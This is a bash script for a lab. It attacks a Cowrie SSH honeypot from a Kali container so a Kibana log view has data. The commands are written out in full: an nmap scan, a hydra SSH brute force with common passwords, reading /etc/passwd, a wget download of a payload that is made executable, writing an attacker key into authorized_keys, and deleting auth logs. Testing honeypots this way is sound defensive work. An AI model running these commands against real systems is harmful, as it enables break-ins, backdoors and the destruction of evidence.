#!/bin/bash
# Run INSIDE the Kali container (authorized lab only):
#   docker compose --profile attack up -d kali
#   docker compose exec kali bash /attacks/run_attacks.sh
set -u
TARGET=cowrie; PORT=2222
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq && apt-get install -y -qq hydra nmap sshpass openssh-client wget >/dev/null
cd /tmp
printf "root\nadmin\ntest\nubuntu\noracle\n" > users.txt
printf "123456\npassword\nadmin123\ntoor\nubuntu\nqwerty\nletmein\nwelcome1\n" > pass.txt
SSH="sshpass -p toor ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -p $PORT root@$TARGET"

echo "[TC1] Port scan";            nmap -sV -p 2222,2223 $TARGET
echo "[TC2] SSH brute force";      hydra -L users.txt -P pass.txt -s $PORT -t 4 ssh://$TARGET
echo "[TC3] Successful login";     $SSH "whoami"
echo "[TC4] Recon commands";       $SSH "uname -a; cat /etc/passwd; id; hostname; ps"
echo "[TC5] Malware download";     $SSH "wget http://example.com/payload.sh; chmod +x payload.sh"
echo "[TC6] Persistence attempt";  $SSH "crontab -l; echo ssh-rsa AAAA > ~/.ssh/authorized_keys"
echo "[TC7] Evasion";              $SSH "history -c; rm -rf /var/log/auth.log"
echo "Done. Check Kibana (http://localhost:5601)."
